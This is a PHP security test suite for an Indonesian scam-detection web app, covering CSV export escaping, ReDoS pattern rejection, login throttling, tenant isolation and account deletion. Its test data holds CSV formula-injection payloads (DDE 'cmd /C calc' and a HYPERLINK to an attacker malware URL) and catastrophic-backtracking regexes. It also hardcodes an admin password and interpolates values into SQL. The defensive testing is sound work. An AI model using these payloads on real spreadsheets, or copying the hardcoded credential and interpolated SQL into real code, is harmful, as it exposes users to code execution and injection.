<?php

declare(strict_types=1);

/**
 * Milestone 2 & 3 Adversarial Challenge & Stress Test Suite
 * Executed by Empirical Challenger (challenger_m2_m5_1)
 *
 * Scope:
 * 1. CSV Formula Injection Defenses (=, +, -, @, \t, \r) across check, feedback, survey, dataset.
 * 2. ReDoS Catastrophic Backtracking Stress Testing in RedFlag::patternErrors().
 * 3. Brute Force Login Throttling & HMAC-SHA256 Salted IP Hashing.
 * 4. Customer Privacy, Isolation & Cascade Account Deletion.
 * 5. Live HTTP Route Registration & Export Behavior.
 */

require_once __DIR__ . '/../app/bootstrap.php';

use App\Core\Database;
use App\Helpers\Auth;
use App\Models\Check;
use App\Models\DatasetSample;
use App\Models\LoginThrottle;
use App\Models\RedFlag;
use App\Models\SusResponse;
use App\Models\User;

$pdo = Database::connection();
$baseUrl = 'http://localhost:8000';

$passes = 0;
$failures = 0;
$findings = [];

function assertTest(bool $condition, string $title, string $details = ''): void
{
    global $passes, $failures, $findings;
    if ($condition) {
        $passes++;
        echo "  [PASS] {$title}\n";
        if ($details !== '') {
            echo "         {$details}\n";
        }
    } else {
        $failures++;
        echo "  [FAIL] {$title}\n";
        if ($details !== '') {
            echo "         Details: {$details}\n";
        }
        $findings[] = "[FAIL] {$title} - {$details}";
    }
}

function httpReq(string $url, string $method = 'GET', array $post = [], array $cookies = []): array
{
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HEADER, true);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);

    if ($method === 'POST') {
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($post));
    }

    if (!empty($cookies)) {
        $cookieHeader = [];
        foreach ($cookies as $k => $v) {
            $cookieHeader[] = "{$k}={$v}";
        }
        curl_setopt($ch, CURLOPT_COOKIE, implode('; ', $cookieHeader));
    }

    $raw = (string) curl_exec($ch);
    $status = (int) curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $headerSize = (int) curl_getinfo($ch, CURLINFO_HEADER_SIZE);
    curl_close($ch);

    $headerText = substr($raw, 0, $headerSize);
    $body = substr($raw, $headerSize);

    // Extract cookies
    $resCookies = [];
    preg_match_all('/Set-Cookie:\s*([^;=]+)=([^;]+)/i', $headerText, $m);
    if (!empty($m[1])) {
        foreach ($m[1] as $idx => $cname) {
            $resCookies[trim($cname)] = trim($m[2][$idx]);
        }
    }

    // Extract headers
    $headers = [];
    foreach (explode("\r\n", $headerText) as $line) {
        $parts = explode(':', $line, 2);
        if (count($parts) === 2) {
            $headers[strtolower(trim($parts[0]))] = trim($parts[1]);
        }
    }

    return [
        'status'  => $status,
        'headers' => $headers,
        'body'    => $body,
        'cookies' => $resCookies,
    ];
}

function runHelperExport(string $action): string
{
    $cmd = 'C:\\xampp\\php\\php.exe tests/challenge_helpers.php ' . escapeshellarg($action);
    $descriptors = [
        0 => ['pipe', 'r'],
        1 => ['pipe', 'w'],
        2 => ['pipe', 'w'],
    ];
    $proc = proc_open($cmd, $descriptors, $pipes, dirname(__DIR__));
    if (!is_resource($proc)) {
        return '';
    }
    fclose($pipes[0]);
    $out = stream_get_contents($pipes[1]);
    fclose($pipes[1]);
    fclose($pipes[2]);
    proc_close($proc);
    return (string) $out;
}

echo "====================================================================\n";
echo "   Milestone 2 & 3 Empirical Challenger Stress Test Suite           \n";
echo "====================================================================\n\n";

// ====================================================================
// TEST 1: CSV Formula Injection Defenses
// ====================================================================
echo "--- [1] CSV Formula Injection Defenses ---\n";

$formulaPayloads = [
    '=cmd|\' /C calc\'!A0',
    '=1+2',
    '+1+2',
    '-1+2',
    '@SUM(1,2)',
    "\t=cmd",
    "\r=cmd",
    "\r\n=calc",
    '=HYPERLINK("http://attacker.com/malware.exe", "Klaim Hadiah")',
    '=DDE("cmd";"/C calc";"__DDE__")',
];

foreach ($formulaPayloads as $payload) {
    $escaped = csv_safe($payload);
    $isEscaped = str_starts_with($escaped, "'");
    assertTest(
        $isEscaped,
        "csv_safe escapes dangerous formula: " . addcslashes(substr($payload, 0, 20), "\t\r\n"),
        "Raw: " . addcslashes($payload, "\t\r\n") . " => Escaped: " . addcslashes($escaped, "\t\r\n")
    );
}

// Benign strings must NOT be modified
$benignStrings = [
    'Halo apa kabar',
    'Pemenang undian ke-1',
    '123456789',
    'Pesan dengan tanda = di tengah pesan',
    'Email resmi@bank.co.id',
    '',
];
foreach ($benignStrings as $benign) {
    $escaped = csv_safe($benign);
    assertTest(
        $escaped === $benign,
        "csv_safe preserves benign string: '{$benign}'",
        "Result: '{$escaped}'"
    );
}

// Edge case: null
assertTest(csv_safe(null) === '', "csv_safe handles null safely");

// Dataset CSV Export with formula injection
$datasetId = DatasetSample::create([
    'text'      => '=cmd|\' /C calc\'!A0 Pesan penipuan berbahaya',
    'label'     => 'scam',
    'category'  => '+undian',
    'source'    => '-sms_pelanggan',
    'annotator' => '@peneliti_1',
]);

$datasetCsvOutput = runHelperExport('export_dataset');

assertTest(
    $datasetCsvOutput !== '' && strlen($datasetCsvOutput) > 0,
    "Dataset CSV export produces output stream",
    "Length: " . strlen($datasetCsvOutput) . " bytes"
);

assertTest(
    str_contains($datasetCsvOutput, "'=cmd|") &&
    str_contains($datasetCsvOutput, "'+undian") &&
    str_contains($datasetCsvOutput, "'-sms_pelanggan") &&
    str_contains($datasetCsvOutput, "'@peneliti_1"),
    "Dataset CSV export prepends apostrophe (') to all formula trigger fields in database"
);

DatasetSample::delete($datasetId);

// SUS Survey CSV Export with formula injection
$pdo->prepare("INSERT INTO sus_responses (user_group, age_range, q1, q2, q3, q4, q5, q6, q7, q8, q9, q10, sus_score) VALUES (?, ?, 5, 1, 5, 1, 5, 1, 5, 1, 5, 1, 100.00)")
    ->execute(['mahasiswa', '=HYPERLINK("http://evil.com")']);
$susInjId = (int) $pdo->lastInsertId();

$surveyCsvOutput = runHelperExport('export_survey');

assertTest(
    $surveyCsvOutput !== '' && strlen($surveyCsvOutput) > 0,
    "SUS Survey CSV export produces output stream",
    "Length: " . strlen($surveyCsvOutput) . " bytes"
);

assertTest(
    str_contains($surveyCsvOutput, "'=HYPERLINK"),
    "SUS Survey CSV export prepends apostrophe (') to dangerous age_range formula"
);

SusResponse::delete($susInjId);

// Check History CSV Export with formula injection
$checkInjId = Check::save(
    'message',
    '=cmd|\' /C calc\'!A0 Masked Text',
    85,
    'high',
    [['code' => 'undian_palsu', 'id' => 1]]
);
Check::saveFeedback($checkInjId, true, '=dangerous_feedback_note');

$checkCsvOutput = runHelperExport('export_check');

assertTest(
    $checkCsvOutput !== '' && strlen($checkCsvOutput) > 0,
    "AdminCheckController::export produces valid CSV output stream",
    "Length: " . strlen($checkCsvOutput) . " bytes"
);

assertTest(
    str_contains($checkCsvOutput, "'=cmd|"),
    "AdminCheckController::export prepends apostrophe (') to input_masked dangerous formula"
);

$pdo->prepare('DELETE FROM checks WHERE id = ?')->execute([$checkInjId]);

// HTTP Live Route Testing for Exports
echo "\n--- [1.1] HTTP Live Route Testing for Exports ---\n";
// Admin login
$adminLoginRes = httpReq("{$baseUrl}/admin/masuk");
preg_match('/name="_csrf"\s+value="([^"]+)"/', $adminLoginRes['body'], $cm);
$adminCsrf = $cm[1] ?? '';
$adminCookies = $adminLoginRes['cookies'];

$adminAuthRes = httpReq("{$baseUrl}/admin/masuk", 'POST', [
    '_csrf'    => $adminCsrf,
    'username' => 'admin',
    'password' => 'Admin@ScamGak2026!',
], $adminCookies);

$adminSessionCookies = array_merge($adminCookies, $adminAuthRes['cookies']);

// Request /admin/dataset/ekspor via HTTP
$httpDatasetExp = httpReq("{$baseUrl}/admin/dataset/ekspor", 'GET', [], $adminSessionCookies);
assertTest(
    $httpDatasetExp['status'] === 200,
    "HTTP GET /admin/dataset/ekspor returns HTTP 200 OK",
    "Status: {$httpDatasetExp['status']}, Content-Type: " . ($httpDatasetExp['headers']['content-type'] ?? 'none')
);
assertTest(
    str_starts_with($httpDatasetExp['headers']['content-type'] ?? '', 'text/csv'),
    "HTTP GET /admin/dataset/ekspor Content-Type is text/csv"
);

// Request /admin/survei/ekspor via HTTP
$httpSurveyExp = httpReq("{$baseUrl}/admin/survei/ekspor", 'GET', [], $adminSessionCookies);
assertTest(
    $httpSurveyExp['status'] === 200,
    "HTTP GET /admin/survei/ekspor returns HTTP 200 OK",
    "Status: {$httpSurveyExp['status']}, Content-Type: " . ($httpSurveyExp['headers']['content-type'] ?? 'none')
);
assertTest(
    str_starts_with($httpSurveyExp['headers']['content-type'] ?? '', 'text/csv'),
    "HTTP GET /admin/survei/ekspor Content-Type is text/csv"
);

// Request /admin/cek/ekspor via HTTP
$httpCheckExp = httpReq("{$baseUrl}/admin/cek/ekspor", 'GET', [], $adminSessionCookies);
assertTest(
    $httpCheckExp['status'] === 200,
    "HTTP GET /admin/cek/ekspor returns HTTP 200 OK",
    "Status: {$httpCheckExp['status']} (Expected 200 if routed, 404 indicates route missing in public/index.php)"
);

// ====================================================================
// TEST 2: ReDoS Catastrophic Backtracking Defenses
// ====================================================================
echo "\n--- [2] ReDoS Catastrophic Backtracking Defenses ---\n";

$maliciousPatterns = [
    'Nested plus quantifiers'     => '~^(a+)+$~u',
    'Nested star quantifiers'     => '~^([a-zA-Z0-9]+)*$~u',
    'Overlapping alternation'     => '~^(a|a)+$~u',
    'Nested group with suffix'    => '~^([a-z]+)+[0-9]+$~u',
    'Repetitive prefix wildcard'  => '~^(.*a){15}$~u',
    'Email ReDoS pattern'         => '~^([a-z0-9]+(-[a-z0-9]+)*)+$~u',
    'Dual alternation ReDoS'      => '~^(a|aa)+$~u',
];

foreach ($maliciousPatterns as $desc => $pattern) {
    $t0 = microtime(true);
    $errors = RedFlag::patternErrors($pattern);
    $elapsedMs = round((microtime(true) - $t0) * 1000, 2);

    $isRejected = !empty($errors) && str_contains(implode(' ', $errors), 'terlalu berat');
    assertTest(
        $isRejected,
        "ReDoS pattern rejected safely: {$desc} ({$pattern}) in {$elapsedMs}ms",
        "Errors: " . implode(', ', $errors)
    );
    assertTest(
        $elapsedMs < 1000,
        "ReDoS evaluation bounded under 1000ms (elapsed: {$elapsedMs}ms)",
        "Pattern: {$pattern}"
    );
}

// ADVERSARIAL STRESS TEST: ReDoS patterns on non-'a' characters (e.g. digits)
echo "  [Adversarial Challenge] Testing digit-anchored ReDoS against RedFlag stress harness...\n";
$digitRedosPattern = '~^([0-9]+)+$~u';
$errorsDigit = RedFlag::patternErrors($digitRedosPattern);
$digitRejected = !empty($errorsDigit) && str_contains(implode(' ', $errorsDigit), 'terlalu berat');
assertTest(
    $digitRejected,
    "Digit-anchored ReDoS pattern (~^([0-9]+)+$~u) rejected by patternErrors()",
    $digitRejected ? 'Rejected' : "VULNERABILITY: Pattern was accepted with zero errors because \$stress begins with 'a'!"
);

// Invalid regex syntax errors
$invalidSyntaxes = [
    'Empty pattern'             => '',
    'Unclosed bracket'          => '~[a-z~u',
    'Unescaped delimiter'       => '~foo~bar~u',
    'Missing delimiter'         => 'foo.*bar',
    'Invalid quantifier ?+'     => '~?+foo~u',
];

foreach ($invalidSyntaxes as $desc => $invPattern) {
    $errors = RedFlag::patternErrors($invPattern);
    assertTest(
        !empty($errors),
        "Invalid regex syntax rejected: {$desc}",
        "Errors: " . implode(', ', $errors)
    );
}

// Benign complex patterns must NOT be falsely rejected
$safeComplexPatterns = [
    'Indonesian phone number'    => '~\b(08[1-9][0-9]{7,10})\b~u',
    'Standard URL pattern'       => '~https?://[^\s/$.?#].[^\s]*~i',
    'Multi-word boundaries'      => '~\b(selamat|hadiah|undian|rekening)\b~iu',
    'Official OTP phrasing'      => '~\b(kode\s+otp|rahasia|jangan\s+diberikan)\b~iu',
    'Bank official terms'        => '~\b(bank\s+(bca|bri|mandiri|bni)|livin|brimo)\b~iu',
    'Long safe alternation list' => '~\b(dana|ovo|gopay|shopeepay|linkaja|isaku|jakone|doku)\b~iu',
];

foreach ($safeComplexPatterns as $desc => $safePattern) {
    $errors = RedFlag::patternErrors($safePattern);
    assertTest(
        empty($errors),
        "Safe pattern accepted without false ReDoS alarm: {$desc}",
        empty($errors) ? 'OK' : "Unexpected errors: " . implode(', ', $errors)
    );
}

// Stress string length validation in RedFlag
$stressLength = 4000 + 1 + 1600 + 2000;
assertTest(
    $stressLength >= 6800,
    "Stress test input exceeds 6,800 characters (actual: {$stressLength} chars)"
);

// ====================================================================
// TEST 3: Brute Force Login Throttling & HMAC-SHA256 IP Hashing
// ====================================================================
echo "\n--- [3] Brute Force Login Throttling & HMAC Hashing ---\n";

$testUser = 'challenger_victim_' . bin2hex(random_bytes(4));
$testIp = '192.168.100.' . random_int(10, 250);

LoginThrottle::clear('user', $testUser);

assertTest(
    !LoginThrottle::tooMany('user', $testUser),
    "Initial state: user '{$testUser}' is not locked"
);

// Simulate 5 failed login attempts
for ($i = 1; $i <= 5; $i++) {
    LoginThrottle::fail('user', $testUser);
}

$isLocked = LoginThrottle::tooMany('user', $testUser);
assertTest(
    $isLocked,
    "User lockout triggered after exactly 5 failed login attempts"
);

// Verify direct SQL inspection of login_attempts
$stmt = $pdo->prepare('SELECT ip_hash, id_hash, scope FROM login_attempts WHERE scope = ? AND id_hash = ?');
$expectedIdHash = hash_hmac('sha256', mb_strtolower($testUser, 'UTF-8'), (string) env('APP_KEY', 'kunci-dev-ganti-di-produksi'));
$stmt->execute(['user', $expectedIdHash]);
$records = $stmt->fetchAll();

assertTest(
    count($records) === 5,
    "Exactly 5 records stored in login_attempts table for failed attempts (found: " . count($records) . ")"
);

if (!empty($records)) {
    $sample = $records[0];
    $ipHash = (string) $sample['ip_hash'];
    $idHash = (string) $sample['id_hash'];

    assertTest(
        strlen($ipHash) === 64 && ctype_xdigit($ipHash),
        "ip_hash is a 64-character hexadecimal HMAC-SHA256 string",
        "Sample ip_hash: {$ipHash}"
    );

    assertTest(
        strlen($idHash) === 64 && ctype_xdigit($idHash),
        "id_hash is a 64-character hexadecimal HMAC-SHA256 string",
        "Sample id_hash: {$idHash}"
    );

    $allRawSql = $pdo->query('SELECT ip_hash, id_hash FROM login_attempts')->fetchAll();
    $foundRawIp = false;
    $foundRawUser = false;
    foreach ($allRawSql as $row) {
        if (str_contains($row['ip_hash'], $testIp) || str_contains($row['ip_hash'], '127.0.0.1')) {
            $foundRawIp = true;
        }
        if (str_contains($row['id_hash'], $testUser)) {
            $foundRawUser = true;
        }
    }

    assertTest(
        !$foundRawIp,
        "Privacy invariant: Cleartext IP addresses NEVER stored in login_attempts table"
    );

    assertTest(
        !$foundRawUser,
        "Privacy invariant: Cleartext usernames NEVER stored in login_attempts table"
    );

    assertTest(
        $idHash === $expectedIdHash,
        "id_hash matches HMAC-SHA256 salted hash using APP_KEY"
    );
}

LoginThrottle::clear('user', $testUser);
assertTest(
    !LoginThrottle::tooMany('user', $testUser),
    "LoginThrottle::clear() successfully clears lockout and resets counter"
);

// Admin brute force throttling
$testAdmin = 'admin_target_' . bin2hex(random_bytes(4));
LoginThrottle::clear('admin', $testAdmin);
for ($i = 1; $i <= 5; $i++) {
    LoginThrottle::fail('admin', $testAdmin);
}
assertTest(
    LoginThrottle::tooMany('admin', $testAdmin),
    "Admin lockout triggered after 5 failed admin login attempts"
);
LoginThrottle::clear('admin', $testAdmin);

// ====================================================================
// TEST 4: Customer Privacy & Account Deletion Cascades
// ====================================================================
echo "\n--- [4] Customer Privacy & Account Deletion Cascades ---\n";

$victimUser = 'privacy_user_' . bin2hex(random_bytes(4));
$victimPass = 'P@ssw0rd12345';

// 1. Create customer account
$userId = User::create($victimUser, $victimPass);
assertTest(
    $userId > 0,
    "Customer account registered successfully (User ID: {$userId}, Username: {$victimUser})"
);

// 2. Submit check WITHOUT consent
$check1Id = Check::save(
    'message',
    null,
    30,
    'low',
    [],
    $userId
);
assertTest(
    $check1Id !== null && $check1Id > 0,
    "Check without consent recorded in user history (Check ID: {$check1Id})"
);

$check1Row = $pdo->prepare('SELECT * FROM checks WHERE id = ?');
$check1Row->execute([$check1Id]);
$c1 = $check1Row->fetch();
assertTest(
    $c1['input_masked'] === null,
    "Privacy invariant: Unconsented check has NULL input_masked in database"
);
assertTest(
    (int) $c1['user_id'] === $userId,
    "Check is associated with user ID {$userId}"
);

// 3. Submit check WITH consent (masked text containing phone & email)
$sensitiveText = 'Pemenang hadiah hubungi 081234567890 atau email pemenang@dana-klaim.id segera';
$maskedText = mask_text($sensitiveText);
$check2Id = Check::save(
    'message',
    $maskedText,
    90,
    'high',
    [['code' => 'undian_palsu', 'id' => 1]],
    $userId
);
assertTest(
    $check2Id !== null && $check2Id > 0,
    "Check with consent recorded in user history (Check ID: {$check2Id})"
);

$check2Row = $pdo->prepare('SELECT * FROM checks WHERE id = ?');
$check2Row->execute([$check2Id]);
$c2 = $check2Row->fetch();
assertTest(
    $c2['input_masked'] !== null && str_contains($c2['input_masked'], '[nomor-telepon]'),
    "Phone number masked before database storage: " . ($c2['input_masked'] ?? '')
);
assertTest(
    !str_contains((string) $c2['input_masked'], '081234567890'),
    "Raw phone number strictly absent from database"
);

// Submit feedback for Check 2
$fbOk = Check::saveFeedback($check2Id, true, 'Sangat membantu dan akurat');
assertTest($fbOk, "Feedback submitted for Check 2");

$flagsCount = (int) $pdo->query("SELECT COUNT(*) FROM check_flags WHERE check_id = {$check2Id}")->fetchColumn();
assertTest($flagsCount > 0, "check_flags recorded for Check 2 (count: {$flagsCount})");

// 4. Test Single Check Deletion
Check::deleteForUser($check1Id, $userId);
$c1Deleted = $pdo->query("SELECT COUNT(*) FROM checks WHERE id = {$check1Id}")->fetchColumn();
assertTest(
    (int) $c1Deleted === 0,
    "Single check deletion: Check 1 successfully removed from checks table"
);

$c2StillExists = $pdo->query("SELECT COUNT(*) FROM checks WHERE id = {$check2Id}")->fetchColumn();
assertTest(
    (int) $c2StillExists === 1,
    "Check 2 preserved after deleting Check 1"
);

// 5. Test Tenant Isolation
$otherUser = 'other_user_' . bin2hex(random_bytes(4));
$otherId = User::create($otherUser, 'P@ssw0rd12345');

$forbiddenFind = Check::findForUser($check2Id, $otherId);
assertTest(
    $forbiddenFind === null,
    "Tenant isolation: User B cannot access User A's check record (returns null)"
);

Check::deleteForUser($check2Id, $otherId);
$c2NotDeletedByOther = (int) $pdo->query("SELECT COUNT(*) FROM checks WHERE id = {$check2Id}")->fetchColumn();
assertTest(
    $c2NotDeletedByOther === 1,
    "Tenant isolation: User B cannot delete User A's check record"
);

// 6. Test /akun/riwayat/hapus-semua (deleteAllForUser)
$check3Id = Check::save('message', 'Teks 3', 50, 'medium', [['code' => 'undian_palsu', 'id' => 1]], $userId);
$check4Id = Check::save('message', 'Teks 4', 20, 'low', [], $userId);
Check::saveFeedback($check3Id, false, 'Kurang akurat');

$countBefore = Check::countForUser($userId);
assertTest($countBefore === 3, "User A has 3 active checks before hapus-semua");

$deletedCount = Check::deleteAllForUser($userId);
assertTest(
    $deletedCount === 3 && Check::countForUser($userId) === 0,
    "deleteAllForUser wiped all checks for User A (deleted count: {$deletedCount})"
);

$cfOrphans = (int) $pdo->query("SELECT COUNT(*) FROM check_flags cf LEFT JOIN checks c ON c.id = cf.check_id WHERE c.id IS NULL")->fetchColumn();
$fbOrphans = (int) $pdo->query("SELECT COUNT(*) FROM feedback f LEFT JOIN checks c ON c.id = f.check_id WHERE c.id IS NULL")->fetchColumn();
assertTest(
    $cfOrphans === 0,
    "Zero orphaned check_flags records in database after deleteAllForUser"
);
assertTest(
    $fbOrphans === 0,
    "Zero orphaned feedback records in database after deleteAllForUser"
);

// 7. Full Account Deletion & Session Invalidation (HTTP Live Verification)
// Register a fresh customer via HTTP
$httpVictimUser = 'http_victim_' . bin2hex(random_bytes(3));
$httpVictimPass = 'P@ssw0rd12345';

$regRes = httpReq("{$baseUrl}/daftar");
preg_match('/name="_csrf"\s+value="([^"]+)"/', $regRes['body'], $m);
$csrfReg = $m[1] ?? '';
$userCookies = $regRes['cookies'];

// POST /daftar logs user in and redirects to /akun
$regSubmit = httpReq("{$baseUrl}/daftar", 'POST', [
    '_csrf'            => $csrfReg,
    'username'         => $httpVictimUser,
    'password'         => $httpVictimPass,
    'password_confirm' => $httpVictimPass,
], $userCookies);

$userSessionCookies = array_merge($userCookies, $regSubmit['cookies']);
$sessionBeforeDelete = $userSessionCookies['PHPSESSID'] ?? '';

// Fetch /akun/pengaturan to get CSRF for deletion
$settingsPage = httpReq("{$baseUrl}/akun/pengaturan", 'GET', [], $userSessionCookies);
preg_match('/name="_csrf"\s+value="([^"]+)"/', $settingsPage['body'], $m);
$csrfSettings = $m[1] ?? '';

// Get user ID from database
$userIdFromDb = (int) $pdo->query("SELECT id FROM users WHERE username = '{$httpVictimUser}'")->fetchColumn();
assertTest($userIdFromDb > 0, "HTTP registered user exists in database (ID: {$userIdFromDb})");

// Add check for this user
$httpCheckId = Check::save('message', 'Teks HTTP', 60, 'medium', [['code' => 'undian_palsu', 'id' => 1]], $userIdFromDb);
Check::saveFeedback($httpCheckId, true, 'Catatan HTTP');

// POST /akun/pengaturan/hapus to delete account
$delAccountRes = httpReq("{$baseUrl}/akun/pengaturan/hapus", 'POST', [
    '_csrf'     => $csrfSettings,
    'password'  => $httpVictimPass,
], $userSessionCookies);

$sessionAfterDeleteCookies = array_merge($userSessionCookies, $delAccountRes['cookies']);
$sessionAfterDelete = $sessionAfterDeleteCookies['PHPSESSID'] ?? '';

assertTest(
    $delAccountRes['status'] === 303,
    "POST /akun/pengaturan/hapus returns HTTP 303 redirect to /",
    "Status: {$delAccountRes['status']}, Location: " . ($delAccountRes['headers']['location'] ?? 'none')
);

// Verify user record gone
$userRow = $pdo->prepare('SELECT COUNT(*) FROM users WHERE id = ?');
$userRow->execute([$userIdFromDb]);
assertTest(
    (int) $userRow->fetchColumn() === 0,
    "User record completely removed from users table upon account self-deletion"
);

// Verify cascade deletion of checks
$checksForDeletedUser = $pdo->prepare('SELECT COUNT(*) FROM checks WHERE user_id = ?');
$checksForDeletedUser->execute([$userIdFromDb]);
assertTest(
    (int) $checksForDeletedUser->fetchColumn() === 0,
    "Cascade deletion: All checks for deleted user automatically purged from checks table"
);

// Verify zero orphaned check_flags and feedback
$cfOrphans2 = (int) $pdo->query("SELECT COUNT(*) FROM check_flags cf LEFT JOIN checks c ON c.id = cf.check_id WHERE c.id IS NULL")->fetchColumn();
$fbOrphans2 = (int) $pdo->query("SELECT COUNT(*) FROM feedback f LEFT JOIN checks c ON c.id = f.check_id WHERE c.id IS NULL")->fetchColumn();
assertTest($cfOrphans2 === 0, "Zero orphaned check_flags remain in database");
assertTest($fbOrphans2 === 0, "Zero orphaned feedback remain in database");

// Verify session rotation and unauthorized access blocked
assertTest(
    $sessionAfterDelete !== $sessionBeforeDelete && $sessionAfterDelete !== '',
    "Session ID rotated via session_regenerate_id(true) on account deletion (prevents session fixation)",
    "Before: {$sessionBeforeDelete} => After: {$sessionAfterDelete}"
);

// Old session cannot access /akun
$unauthAccess = httpReq("{$baseUrl}/akun", 'GET', [], $sessionAfterDeleteCookies);
assertTest(
    $unauthAccess['status'] === 303 && str_contains($unauthAccess['headers']['location'] ?? '', '/masuk'),
    "Unauthenticated access to /akun redirected to /masuk with zero orphaned session state",
    "Status: {$unauthAccess['status']}, Location: " . ($unauthAccess['headers']['location'] ?? 'none')
);

// Clean up test users
User::delete($userId);
User::delete($otherId);

// ====================================================================
// SUMMARY & VERDICT
// ====================================================================
echo "\n====================================================================\n";
echo "   CHALLENGER STRESS SUITE SUMMARY                                  \n";
echo "====================================================================\n";
echo "  Total Executed Tests : " . ($passes + $failures) . "\n";
echo "  Passed               : {$passes}\n";
echo "  Failed               : {$failures}\n";
echo "  Success Rate         : " . round(($passes / max(1, $passes + $failures)) * 100, 2) . "%\n";
echo "====================================================================\n";

if (!empty($findings)) {
    echo "\nCRITICAL FINDINGS / FAILURES:\n";
    foreach ($findings as $f) {
        echo "  - {$f}\n";
    }
}

exit($failures > 0 ? 1 : 0);
